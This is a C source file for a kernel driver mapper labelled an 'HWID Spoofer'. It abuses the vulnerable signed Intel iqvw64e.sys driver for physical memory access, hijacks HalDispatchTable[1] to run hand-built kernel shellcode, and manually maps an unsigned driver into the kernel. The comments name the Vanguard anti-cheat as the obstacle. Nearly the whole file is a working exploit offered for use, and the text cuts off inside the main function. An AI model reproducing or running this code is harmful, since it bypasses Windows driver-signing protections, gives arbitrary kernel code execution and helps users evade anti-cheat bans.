/*
 * BYOVD Kernel Driver Mapper
 *
 * Maps an unsigned driver into kernel memory using a vulnerable
 * signed driver for physical memory access. No test signing needed.
 *
 * Usage: mapper.exe <hwid_spoofer.sys> [vuln_driver.sys]
 *
 * Default vulnerable driver: iqvw64e.sys (Intel Network Adapter Diagnostic)
 * The vuln driver must be in the same directory or specified as argument.
 *
 * WARNING: This directly manipulates kernel memory. Bugs = BSOD.
 *          Vanguard may blocklist known vulnerable drivers.
 *          Use at your own risk.
 *
 * Build: cl.exe /O2 /W3 mapper.c /link ntdll.lib advapi32.lib
 */

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")

/* ================================================================
 *  NT API declarations
 * ================================================================ */

#define SystemModuleInformation 11
#define SystemModuleInformationEx 77

typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, *PRTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, *PRTL_PROCESS_MODULES;

typedef NTSTATUS (NTAPI *pNtQuerySystemInformation)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *pNtQueryIntervalProfile)(
    ULONG ProfileSource,
    PULONG Interval);

/* ================================================================
 *  Vulnerable driver interface (Intel iqvw64e.sys / "Nal")
 * ================================================================ */

#define VULN_DEVICE_NAME    L"\\\\.\\Nal"
#define VULN_SERVICE_NAME   L"Nal"
#define VULN_DRIVER_DEFAULT L"iqvw64e.sys"

#define IOCTL_NAL_MAP_PHYS      0x80862007
#define IOCTL_NAL_UNMAP_PHYS    0x80862008

#pragma pack(push, 1)
typedef struct _NAL_MAP_INPUT {
    ULONG_PTR SectionOffset;    /* physical address */
    ULONG     Size;             /* bytes to map */
    ULONG     Pad;
} NAL_MAP_INPUT;

typedef struct _NAL_MAP_OUTPUT {
    ULONG_PTR SectionOffset;
    ULONG_PTR MappedVA;         /* kernel VA */
    ULONG_PTR UserVA;           /* user VA */
    ULONG     Size;
} NAL_MAP_OUTPUT;

typedef struct _NAL_UNMAP_INPUT {
    ULONG_PTR SectionOffset;
    ULONG_PTR MappedVA;
    ULONG_PTR UserVA;
    ULONG     Size;
} NAL_UNMAP_INPUT;
#pragma pack(pop)

static HANDLE g_hDevice = INVALID_HANDLE_VALUE;

/* ================================================================
 *  Service management
 * ================================================================ */

static BOOL LoadDriver(LPCWSTR driverPath, LPCWSTR serviceName)
{
    SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) return FALSE;

    SC_HANDLE hSvc = CreateServiceW(hSCM, serviceName, serviceName,
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL, driverPath, NULL, NULL, NULL, NULL, NULL);

    if (!hSvc) {
        if (GetLastError() == ERROR_SERVICE_EXISTS)
            hSvc = OpenServiceW(hSCM, serviceName, SERVICE_ALL_ACCESS);
    }

    if (!hSvc) {
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    BOOL ok = StartServiceW(hSvc, 0, NULL);
    if (!ok && GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
        DeleteService(hSvc);
        CloseServiceHandle(hSvc);
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    CloseServiceHandle(hSvc);
    CloseServiceHandle(hSCM);
    return TRUE;
}

static void UnloadDriver(LPCWSTR serviceName)
{
    SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) return;

    SC_HANDLE hSvc = OpenServiceW(hSCM, serviceName, SERVICE_ALL_ACCESS);
    if (hSvc) {
        SERVICE_STATUS ss;
        ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(hSvc);
        CloseServiceHandle(hSvc);
    }
    CloseServiceHandle(hSCM);
}

/* ================================================================
 *  Physical memory access via vulnerable driver
 * ================================================================ */

static BOOL PhysMap(ULONG_PTR physAddr, ULONG size,
    PULONG_PTR outKernVA, PULONG_PTR outUserVA)
{
    NAL_MAP_INPUT in = { physAddr, size, 0 };
    NAL_MAP_OUTPUT out = {0};
    DWORD ret;

    if (!DeviceIoControl(g_hDevice, IOCTL_NAL_MAP_PHYS,
        &in, sizeof(in), &out, sizeof(out), &ret, NULL))
        return FALSE;

    *outKernVA = out.MappedVA;
    *outUserVA = out.UserVA;
    return TRUE;
}

static void PhysUnmap(ULONG_PTR physAddr, ULONG_PTR kernVA,
    ULONG_PTR userVA, ULONG size)
{
    NAL_UNMAP_INPUT in = { physAddr, kernVA, userVA, size };
    DWORD ret;
    DeviceIoControl(g_hDevice, IOCTL_NAL_UNMAP_PHYS,
        &in, sizeof(in), NULL, 0, &ret, NULL);
}

static BOOL PhysRead(ULONG_PTR physAddr, PVOID buf, ULONG size)
{
    ULONG_PTR kva, uva;
    ULONG mapSize = (size + 0xFFF) & ~0xFFF;

    if (!PhysMap(physAddr & ~0xFFFULL, mapSize, &kva, &uva))
        return FALSE;

    __try {
        RtlCopyMemory(buf, (PVOID)(uva + (physAddr & 0xFFF)), size);
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        PhysUnmap(physAddr & ~0xFFFULL, kva, uva, mapSize);
        return FALSE;
    }

    PhysUnmap(physAddr & ~0xFFFULL, kva, uva, mapSize);
    return TRUE;
}

static BOOL PhysWrite(ULONG_PTR physAddr, PVOID buf, ULONG size)
{
    ULONG_PTR kva, uva;
    ULONG mapSize = (size + 0xFFF) & ~0xFFF;

    if (!PhysMap(physAddr & ~0xFFFULL, mapSize, &kva, &uva))
        return FALSE;

    __try {
        RtlCopyMemory((PVOID)(uva + (physAddr & 0xFFF)), buf, size);
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        PhysUnmap(physAddr & ~0xFFFULL, kva, uva, mapSize);
        return FALSE;
    }

    PhysUnmap(physAddr & ~0xFFFULL, kva, uva, mapSize);
    return TRUE;
}

/* ================================================================
 *  Virtual-to-Physical translation (PML4 page table walk)
 * ================================================================ */

static ULONG_PTR GetDirectoryTableBase(void)
{
    /* CR3 for System process (PID 4) is at a known offset in EPROCESS.
     * We find it by reading the KPCR -> KPRCB -> CurrentThread -> Process.
     * Simpler: read from the known physical address of the System EPROCESS.
     *
     * Alternative: parse the IDT or GDT to find kernel structures.
     *
     * For simplicity, we read CR3 from the first few MB of physical memory
     * where the System EPROCESS typically lives. We search for the
     * self-referencing PML4 entry pattern.
     */

    /* Read the first page directory from physical 0 area.
     * The PML4 self-reference is at PML4[510] on Windows 10+ (randomized).
     * We find it by looking for a PML4 entry that points back to itself. */

    ULONG_PTR dtb = 0;
    UCHAR buf[0x1000];

    /* Scan low physical memory for the System EPROCESS.
     * The DTB/CR3 is stored at offset 0x28 in KPROCESS (EPROCESS base).
     * System EPROCESS is typically in the first 32MB. */

    for (ULONG_PTR addr = 0x100000; addr < 0x2000000; addr += 0x1000) {
        if (!PhysRead(addr, buf, 0x1000)) continue;

        for (ULONG off = 0; off < 0x1000 - 0x200; off += 8) {
            ULONG_PTR candidate = *(PULONG_PTR)(buf + off + 0x28);

            /* Valid DTB: page-aligned, in physical RAM range, not zero */
            if (candidate == 0 || (candidate & 0xFFF) != 0) continue;
            if (candidate > 0x100000000ULL) continue; /* sanity: < 4GB */

            /* Verify: read PML4 at this physical address */
            UCHAR pml4[0x1000];
            if (!PhysRead(candidate, pml4, 0x1000)) continue;

            /* Check for self-referencing entry */
            for (int i = 256; i < 512; i++) {
                ULONG_PTR entry = ((PULONG_PTR)pml4)[i];
                ULONG_PTR pfn = (entry & 0x000FFFFFFFFFF000ULL);
                if (pfn == candidate && (entry & 1)) {
                    dtb = candidate;
                    printf("[+] Found DTB (CR3): 0x%llX (self-ref at PML4[%d])\n",
                        (unsigned long long)dtb, i);
                    return dtb;
                }
            }
        }
    }

    return 0;
}

static ULONG_PTR VirtToPhys(ULONG_PTR dtb, ULONG_PTR virtualAddr)
{
    ULONG_PTR pml4_idx = (virtualAddr >> 39) & 0x1FF;
    ULONG_PTR pdpt_idx = (virtualAddr >> 30) & 0x1FF;
    ULONG_PTR pd_idx   = (virtualAddr >> 21) & 0x1FF;
    ULONG_PTR pt_idx   = (virtualAddr >> 12) & 0x1FF;
    ULONG_PTR offset   = virtualAddr & 0xFFF;

    ULONG_PTR entry;

    /* PML4 */
    if (!PhysRead(dtb + pml4_idx * 8, &entry, 8)) return 0;
    if (!(entry & 1)) return 0;

    /* PDPT */
    ULONG_PTR pdpt_base = entry & 0x000FFFFFFFFFF000ULL;
    if (!PhysRead(pdpt_base + pdpt_idx * 8, &entry, 8)) return 0;
    if (!(entry & 1)) return 0;
    if (entry & 0x80) /* 1GB page */
        return (entry & 0x000FFFFFC0000000ULL) + (virtualAddr & 0x3FFFFFFF);

    /* PD */
    ULONG_PTR pd_base = entry & 0x000FFFFFFFFFF000ULL;
    if (!PhysRead(pd_base + pd_idx * 8, &entry, 8)) return 0;
    if (!(entry & 1)) return 0;
    if (entry & 0x80) /* 2MB page */
        return (entry & 0x000FFFFFFFE00000ULL) + (virtualAddr & 0x1FFFFF);

    /* PT */
    ULONG_PTR pt_base = entry & 0x000FFFFFFFFFF000ULL;
    if (!PhysRead(pt_base + pt_idx * 8, &entry, 8)) return 0;
    if (!(entry & 1)) return 0;

    return (entry & 0x000FFFFFFFFFF000ULL) + offset;
}

/* ================================================================
 *  Kernel memory read/write via page table translation
 * ================================================================ */

static ULONG_PTR g_DTB = 0;

static BOOL KernelRead(ULONG_PTR virtAddr, PVOID buf, ULONG size)
{
    ULONG_PTR phys = VirtToPhys(g_DTB, virtAddr);
    if (!phys) return FALSE;
    return PhysRead(phys, buf, size);
}

static BOOL KernelWrite(ULONG_PTR virtAddr, PVOID buf, ULONG size)
{
    ULONG_PTR phys = VirtToPhys(g_DTB, virtAddr);
    if (!phys) return FALSE;
    return PhysWrite(phys, buf, size);
}

/* ================================================================
 *  Find ntoskrnl base and resolve exports
 * ================================================================ */

static ULONG_PTR g_NtBase = 0;
static ULONG_PTR g_ExAllocatePool = 0;
static ULONG_PTR g_ExFreePool = 0;
static ULONG_PTR g_RtlInitUnicodeString = 0;
static ULONG_PTR g_HalDispatchTable = 0;

static ULONG_PTR FindNtoskrnlBase(void)
{
    pNtQuerySystemInformation NtQSI =
        (pNtQuerySystemInformation)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");

    ULONG needed = 0;
    NtQSI(SystemModuleInformation, NULL, 0, &needed);

    PRTL_PROCESS_MODULES mods = (PRTL_PROCESS_MODULES)malloc(needed);
    if (!mods) return 0;

    if (NtQSI(SystemModuleInformation, mods, needed, &needed) != 0) {
        free(mods);
        return 0;
    }

    ULONG_PTR base = (ULONG_PTR)mods->Modules[0].ImageBase;
    printf("[+] ntoskrnl base: 0x%llX (%s)\n",
        (unsigned long long)base,
        mods->Modules[0].FullPathName + mods->Modules[0].OffsetToFileName);
    free(mods);
    return base;
}

static ULONG_PTR ResolveKernelExport(ULONG_PTR ntBase, const char *funcName)
{
    /* Load ntoskrnl as data to parse its export table */
    HMODULE hNt = LoadLibraryExW(L"ntoskrnl.exe", NULL,
        DONT_RESOLVE_DLL_REFERENCES);
    if (!hNt) return 0;

    ULONG_PTR procAddr = (ULONG_PTR)GetProcAddress(hNt, funcName);
    if (!procAddr) {
        FreeLibrary(hNt);
        return 0;
    }

    ULONG_PTR offset = procAddr - (ULONG_PTR)hNt;
    FreeLibrary(hNt);

    return ntBase + offset;
}

static BOOL ResolveKernelSymbols(void)
{
    g_NtBase = FindNtoskrnlBase();
    if (!g_NtBase) {
        printf("[-] Cannot find ntoskrnl base\n");
        return FALSE;
    }

    g_ExAllocatePool = ResolveKernelExport(g_NtBase, "ExAllocatePoolWithTag");
    g_ExFreePool = ResolveKernelExport(g_NtBase, "ExFreePoolWithTag");
    g_RtlInitUnicodeString = ResolveKernelExport(g_NtBase, "RtlInitUnicodeString");
    g_HalDispatchTable = ResolveKernelExport(g_NtBase, "HalDispatchTable");

    if (!g_ExAllocatePool || !g_HalDispatchTable) {
        printf("[-] Cannot resolve critical kernel symbols\n");
        return FALSE;
    }

    printf("[+] ExAllocatePoolWithTag: 0x%llX\n", (unsigned long long)g_ExAllocatePool);
    printf("[+] HalDispatchTable:      0x%llX\n", (unsigned long long)g_HalDispatchTable);
    return TRUE;
}

/* ================================================================
 *  Kernel code execution via HalDispatchTable[1]
 * ================================================================ */

static ULONG_PTR CallKernelFunction(ULONG_PTR funcAddr, ULONG_PTR arg1,
    ULONG_PTR arg2, ULONG_PTR arg3, ULONG_PTR arg4)
{
    /* HalDispatchTable[1] is called by NtQueryIntervalProfile.
     * Prototype: NTSTATUS HaliQuerySystemInformation(...)
     * We temporarily overwrite it with our target function.
     * First arg (rcx) = ProfileSource param from NtQueryIntervalProfile. */

    ULONG_PTR halSlot = g_HalDispatchTable + 8; /* [1] */
    ULONG_PTR origValue;

    /* Save original */
    if (!KernelRead(halSlot, &origValue, 8)) {
        printf("[-] Cannot read HalDispatchTable[1]\n");
        return 0;
    }

    /* Overwrite with our function */
    if (!KernelWrite(halSlot, &funcAddr, 8)) {
        printf("[-] Cannot write HalDispatchTable[1]\n");
        return 0;
    }

    /* Trigger via NtQueryIntervalProfile
     * This calls HalDispatchTable[1](arg1, arg2) in kernel mode.
     * For ExAllocatePoolWithTag: arg1=PoolType, arg2=Size, arg3=Tag
     * The NtQueryIntervalProfile only passes 2 args natively,
     * but rcx=ProfileSource, rdx=&Interval.
     *
     * For a clean call with more args, we use a shellcode trampoline. */

    pNtQueryIntervalProfile NtQIP =
        (pNtQueryIntervalProfile)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), "NtQueryIntervalProfile");

    ULONG interval = 0;
    NtQIP((ULONG)arg1, &interval);

    /* Restore original */
    KernelWrite(halSlot, &origValue, 8);

    /* For ExAllocatePoolWithTag, the return value is in rax.
     * Unfortunately we can't easily get rax from NtQueryIntervalProfile.
     * We need a different approach: write a small shellcode that stores
     * the result at a known address. */

    return (ULONG_PTR)interval;
}

/* ================================================================
 *  Shellcode-based kernel execution
 * ================================================================ */

/*
 * We allocate a small physical memory region, write shellcode there,
 * and execute it via HalDispatchTable hijack.
 *
 * Shellcode layout:
 * [0x000] Result storage (8 bytes)
 * [0x008] Arg1 (8 bytes)
 * [0x010] Arg2 (8 bytes)
 * [0x018] Arg3 (8 bytes)
 * [0x020] Arg4 (8 bytes)
 * [0x028] Target function address (8 bytes)
 * [0x030] Shellcode start:
 *         mov rax, [rip - 0x0E]   ; load target addr
 *         mov rcx, [rip - 0x31]   ; arg1
 *         mov rdx, [rip - 0x31]   ; arg2
 *         mov r8,  [rip - 0x31]   ; arg3
 *         mov r9,  [rip - 0x31]   ; arg4
 *         sub rsp, 0x28           ; shadow space
 *         call rax
 *         add rsp, 0x28
 *         mov [rip - XX], rax     ; store result
 *         ret
 */

static ULONG_PTR g_ShellcodeVA = 0;
static ULONG_PTR g_ShellcodePA = 0;

static BOOL SetupShellcode(void)
{
    /* Find a free physical page for our shellcode */
    /* We'll use a page in the low physical memory region */
    UCHAR zeroBuf[0x1000];
    RtlZeroMemory(zeroBuf, sizeof(zeroBuf));

    /* Search for a zeroed page (likely free) above 1MB */
    for (ULONG_PTR pa = 0x200000; pa < 0x1000000; pa += 0x1000) {
        UCHAR page[0x1000];
        if (!PhysRead(pa, page, 0x1000)) continue;

        BOOL allZero = TRUE;
        for (int i = 0; i < 0x1000; i++) {
            if (page[i] != 0) { allZero = FALSE; break; }
        }

        if (allZero) {
            g_ShellcodePA = pa;
            printf("[+] Shellcode page at PA 0x%llX\n", (unsigned long long)pa);

            /* Map this page to get a kernel VA for it */
            ULONG_PTR kva, uva;
            if (PhysMap(pa, 0x1000, &kva, &uva)) {
                g_ShellcodeVA = kva;
                printf("[+] Shellcode kernel VA: 0x%llX\n", (unsigned long long)kva);
                PhysUnmap(pa, kva, uva, 0x1000);
                return TRUE;
            }
        }
    }

    printf("[-] Cannot find free physical page for shellcode\n");
    return FALSE;
}

static ULONG_PTR ExecKernelShellcode(ULONG_PTR funcAddr,
    ULONG_PTR arg1, ULONG_PTR arg2, ULONG_PTR arg3, ULONG_PTR arg4)
{
    if (!g_ShellcodePA) return 0;

    /*
     * Shellcode (x64):
     * offset 0x00: [result]    dq 0
     * offset 0x08: [arg1]     dq arg1
     * offset 0x10: [arg2]     dq arg2
     * offset 0x18: [arg3]     dq arg3
     * offset 0x20: [arg4]     dq arg4
     * offset 0x28: [target]   dq funcAddr
     * offset 0x30: code start
     */

    UCHAR shellBuf[0x100];
    RtlZeroMemory(shellBuf, sizeof(shellBuf));

    /* Data */
    *(PULONG_PTR)(shellBuf + 0x00) = 0;            /* result */
    *(PULONG_PTR)(shellBuf + 0x08) = arg1;
    *(PULONG_PTR)(shellBuf + 0x10) = arg2;
    *(PULONG_PTR)(shellBuf + 0x18) = arg3;
    *(PULONG_PTR)(shellBuf + 0x20) = arg4;
    *(PULONG_PTR)(shellBuf + 0x28) = funcAddr;

    /* Code at offset 0x30 */
    ULONG off = 0x30;
    ULONG_PTR codeBase = g_ShellcodeVA + off;

    /* push rbx */
    shellBuf[off++] = 0x53;
    /* sub rsp, 0x28 (shadow space + alignment) */
    shellBuf[off++] = 0x48; shellBuf[off++] = 0x83;
    shellBuf[off++] = 0xEC; shellBuf[off++] = 0x28;

    /* mov rcx, [rip + offset_to_arg1] */
    /* arg1 is at shellcodeVA + 0x08, code is at shellcodeVA + off */
    /* RIP-relative: target - (rip_after_instruction) */
    /* Use absolute addressing via r10 instead for simplicity */

    /* lea r10, [rip - (off + 7)] ; points to shellBuf[0] */
    shellBuf[off++] = 0x4C; shellBuf[off++] = 0x8D;
    shellBuf[off++] = 0x15;
    INT32 disp = -(INT32)(off + 4);  /* RIP-relative to base */
    *(PINT32)(shellBuf + off) = disp;
    off += 4;

    /* mov rcx, [r10 + 0x08] ; arg1 */
    shellBuf[off++] = 0x49; shellBuf[off++] = 0x8B;
    shellBuf[off++] = 0x4A; shellBuf[off++] = 0x08;

    /* mov rdx, [r10 + 0x10] ; arg2 */
    shellBuf[off++] = 0x49; shellBuf[off++] = 0x8B;
    shellBuf[off++] = 0x52; shellBuf[off++] = 0x10;

    /* mov r8, [r10 + 0x18] ; arg3 */
    shellBuf[off++] = 0x4D; shellBuf[off++] = 0x8B;
    shellBuf[off++] = 0x42; shellBuf[off++] = 0x18;

    /* mov r9, [r10 + 0x20] ; arg4 */
    shellBuf[off++] = 0x4D; shellBuf[off++] = 0x8B;
    shellBuf[off++] = 0x4A; shellBuf[off++] = 0x20;

    /* mov rax, [r10 + 0x28] ; target func */
    shellBuf[off++] = 0x49; shellBuf[off++] = 0x8B;
    shellBuf[off++] = 0x42; shellBuf[off++] = 0x28;

    /* call rax */
    shellBuf[off++] = 0xFF; shellBuf[off++] = 0xD0;

    /* mov [r10], rax ; store result */
    shellBuf[off++] = 0x49; shellBuf[off++] = 0x89;
    shellBuf[off++] = 0x02;

    /* add rsp, 0x28 */
    shellBuf[off++] = 0x48; shellBuf[off++] = 0x83;
    shellBuf[off++] = 0xC4; shellBuf[off++] = 0x28;
    /* pop rbx */
    shellBuf[off++] = 0x5B;
    /* xor eax, eax ; return STATUS_SUCCESS */
    shellBuf[off++] = 0x33; shellBuf[off++] = 0xC0;
    /* ret */
    shellBuf[off++] = 0xC3;

    /* Write shellcode to physical memory */
    if (!PhysWrite(g_ShellcodePA, shellBuf, off)) {
        printf("[-] Cannot write shellcode\n");
        return 0;
    }

    /* Execute via HalDispatchTable[1] hijack */
    ULONG_PTR halSlot = g_HalDispatchTable + 8;
    ULONG_PTR origHal;

    KernelRead(halSlot, &origHal, 8);

    ULONG_PTR shellEntry = g_ShellcodeVA + 0x30;
    KernelWrite(halSlot, &shellEntry, 8);

    /* Trigger */
    pNtQueryIntervalProfile NtQIP =
        (pNtQueryIntervalProfile)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), "NtQueryIntervalProfile");
    ULONG dummy = 0;
    NtQIP(2, &dummy);

    /* Restore HalDispatchTable */
    KernelWrite(halSlot, &origHal, 8);

    /* Read result */
    ULONG_PTR result = 0;
    PhysRead(g_ShellcodePA, &result, 8);

    /* Clean shellcode page */
    UCHAR zeros[0x100];
    RtlZeroMemory(zeros, sizeof(zeros));
    PhysWrite(g_ShellcodePA, zeros, sizeof(zeros));

    return result;
}

/* ================================================================
 *  Kernel pool allocation
 * ================================================================ */

static ULONG_PTR KernelAlloc(ULONG size)
{
    /* ExAllocatePoolWithTag(NonPagedPool=0, Size, Tag='DIWS') */
    return ExecKernelShellcode(g_ExAllocatePool,
        0,          /* NonPagedPool */
        size,
        0x53574944, /* 'DIWS' */
        0);
}

static void KernelFree(ULONG_PTR addr)
{
    if (g_ExFreePool && addr)
        ExecKernelShellcode(g_ExFreePool, addr, 0x53574944, 0, 0);
}

/* ================================================================
 *  PE Manual Mapping
 * ================================================================ */

static PVOID ReadFileToMem(LPCWSTR path, PULONG outSize)
{
    HANDLE hFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    ULONG size = GetFileSize(hFile, NULL);
    PVOID buf = VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) { CloseHandle(hFile); return NULL; }

    DWORD read;
    ReadFile(hFile, buf, size, &read, NULL);
    CloseHandle(hFile);
    *outSize = size;
    return buf;
}

static BOOL MapDriverToKernel(LPCWSTR driverPath, PUNICODE_STRING regPath)
{
    ULONG fileSize;
    PVOID rawImage = ReadFileToMem(driverPath, &fileSize);
    if (!rawImage) {
        printf("[-] Cannot read driver file: %ls\n", driverPath);
        return FALSE;
    }

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)rawImage;
    PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)((PUCHAR)rawImage + dos->e_lfanew);

    if (dos->e_magic != IMAGE_DOS_SIGNATURE || nt->Signature != IMAGE_NT_SIGNATURE) {
        printf("[-] Invalid PE file\n");
        VirtualFree(rawImage, 0, MEM_RELEASE);
        return FALSE;
    }

    ULONG imageSize = nt->OptionalHeader.SizeOfImage;
    printf("[+] Driver image size: 0x%X\n", imageSize);

    /* Allocate kernel memory */
    ULONG_PTR kernBase = KernelAlloc(imageSize);
    if (!kernBase) {
        printf("[-] Kernel allocation failed\n");
        VirtualFree(rawImage, 0, MEM_RELEASE);
        return FALSE;
    }
    printf("[+] Kernel allocation at: 0x%llX\n", (unsigned long long)kernBase);

    /* Prepare local image copy */
    PVOID localImage = VirtualAlloc(NULL, imageSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!localImage) {
        KernelFree(kernBase);
        VirtualFree(rawImage, 0, MEM_RELEASE);
        return FALSE;
    }

    /* Copy headers */
    RtlCopyMemory(localImage, rawImage, nt->OptionalHeader.SizeOfHeaders);

    /* Copy sections */
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData > 0) {
            RtlCopyMemory(
                (PUCHAR)localImage + sec[i].VirtualAddress,
                (PUCHAR)rawImage + sec[i].PointerToRawData,
                sec[i].SizeOfRawData);
        }
    }

    /* Apply relocations */
    ULONG_PTR delta = kernBase - nt->OptionalHeader.ImageBase;
    if (delta != 0) {
        PIMAGE_DATA_DIRECTORY relocDir =
            &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];

        if (relocDir->Size > 0) {
            PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)
                ((PUCHAR)localImage + relocDir->VirtualAddress);
            PUCHAR relocEnd = (PUCHAR)reloc + relocDir->Size;

            while ((PUCHAR)reloc < relocEnd && reloc->SizeOfBlock > 0) {
                ULONG count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
                PUSHORT entries = (PUSHORT)((PUCHAR)reloc + sizeof(IMAGE_BASE_RELOCATION));

                for (ULONG j = 0; j < count; j++) {
                    USHORT type = entries[j] >> 12;
                    USHORT off = entries[j] & 0xFFF;

                    if (type == IMAGE_REL_BASED_DIR64) {
                        PULONG_PTR patchAddr = (PULONG_PTR)
                            ((PUCHAR)localImage + reloc->VirtualAddress + off);
                        *patchAddr += delta;
                    } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                        PULONG patchAddr = (PULONG)
                            ((PUCHAR)localImage + reloc->VirtualAddress + off);
                        *patchAddr += (ULONG)delta;
                    }
                }

                reloc = (PIMAGE_BASE_RELOCATION)((PUCHAR)reloc + reloc->SizeOfBlock);
            }
        }
    }
    printf("[+] Relocations applied (delta=0x%llX)\n", (unsigned long long)delta);

    /* Resolve imports */
    PIMAGE_DATA_DIRECTORY importDir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];

    if (importDir->Size > 0) {
        PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)
            ((PUCHAR)localImage + importDir->VirtualAddress);

        while (imp->Name) {
            PCHAR dllName = (PCHAR)localImage + imp->Name;

            /* All kernel driver imports come from ntoskrnl or HAL */
            HMODULE hMod = LoadLibraryExA(dllName, NULL, DONT_RESOLVE_DLL_REFERENCES);
            ULONG_PTR modBase = g_NtBase; /* default: ntoskrnl */

            if (_stricmp(dllName, "HAL.dll") == 0 || _stricmp(dllName, "hal.dll") == 0) {
                /* Find hal.dll base via SystemModuleInformation */
                /* For simplicity, resolve from ntoskrnl forwarders */
            }

            PIMAGE_THUNK_DATA64 origThunk = (PIMAGE_THUNK_DATA64)
                ((PUCHAR)localImage + imp->OriginalFirstThunk);
            PIMAGE_THUNK_DATA64 thunk = (PIMAGE_THUNK_DATA64)
                ((PUCHAR)localImage + imp->FirstThunk);

            while (origThunk->u1.AddressOfData) {
                if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    /* Ordinal import — resolve via export table */
                    thunk->u1.Function = 0;
                } else {
                    PIMAGE_IMPORT_BY_NAME ibn = (PIMAGE_IMPORT_BY_NAME)
                        ((PUCHAR)localImage + origThunk->u1.AddressOfData);

                    ULONG_PTR resolved = 0;
                    if (hMod) {
                        ULONG_PTR localAddr = (ULONG_PTR)GetProcAddress(hMod, ibn->Name);
                        if (localAddr) {
                            ULONG_PTR rva = localAddr - (ULONG_PTR)hMod;
                            resolved = modBase + rva;
                        }
                    }
                    if (!resolved)
                        resolved = ResolveKernelExport(g_NtBase, ibn->Name);

                    thunk->u1.Function = resolved;

                    if (!resolved)
                        printf("[!] Unresolved import: %s!%s\n", dllName, ibn->Name);
                }
                origThunk++;
                thunk++;
            }

            if (hMod) FreeLibrary(hMod);
            imp++;
        }
    }
    printf("[+] Imports resolved\n");

    /* Copy mapped image to kernel */
    ULONG_PTR physBase = VirtToPhys(g_DTB, kernBase);
    if (!physBase) {
        printf("[-] Cannot translate kernel allocation VA to PA\n");
        KernelFree(kernBase);
        VirtualFree(localImage, 0, MEM_RELEASE);
        VirtualFree(rawImage, 0, MEM_RELEASE);
        return FALSE;
    }

    /* Write in page-sized chunks */
    for (ULONG off = 0; off < imageSize; off += 0x1000) {
        ULONG chunk = min(0x1000, imageSize - off);
        ULONG_PTR chunkPA = VirtToPhys(g_DTB, kernBase + off);
        if (chunkPA) {
            PhysWrite(chunkPA, (PUCHAR)localImage + off, chunk);
        }
    }
    printf("[+] Driver image written to kernel memory\n");

    /* Call DriverEntry */
    ULONG_PTR entryPoint = kernBase + nt->OptionalHeader.AddressOfEntryPoint;
    printf("[+] Calling DriverEntry at 0x%llX\n", (unsigned long long)entryPoint);

    /* DriverEntry(PDRIVER_OBJECT, PUNICODE_STRING)
     * We pass NULL for DriverObject (our driver handles this)
     * and a pointer to a registry path string in kernel memory */

    ULONG_PTR status = ExecKernelShellcode(entryPoint,
        0,      /* DriverObject = NULL (manually mapped, no object) */
        0,      /* RegistryPath = NULL */
        0, 0);

    printf("[+] DriverEntry returned: 0x%llX\n", (unsigned long long)status);

    VirtualFree(localImage, 0, MEM_RELEASE);
    VirtualFree(rawImage, 0, MEM_RELEASE);

    if (status == 0) {
        printf("[+] Driver loaded successfully!\n");
        return TRUE;
    } else {
        printf("[-] DriverEntry failed, freeing kernel memory\n");
        KernelFree(kernBase);
        return FALSE;
    }
}

/* ================================================================
 *  Main
 * ================================================================ */

int wmain(int argc, wchar_t *argv[])
{
    printf("========================================\n");
    printf("  HWID Spoofer — BYOVD Kernel Mapper\n");
    printf("========================================\n\n");

    if (argc < 2) {
        printf("Usage: mapper.exe <hwid_spoofer.sys> [vuln_driver.sys]\n");
        return 1;
    }

    LPCWSTR driverPath = argv[1];
    LPCWSTR vulnPath = (argc >= 3) ? argv[2] : VULN_DRIVER_DEFAULT;

    /* Verify files exist */
    if (GetFileAttributesW(driverPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[-] Driver not found: %ls\n", driverPath);
        return 1;
    }

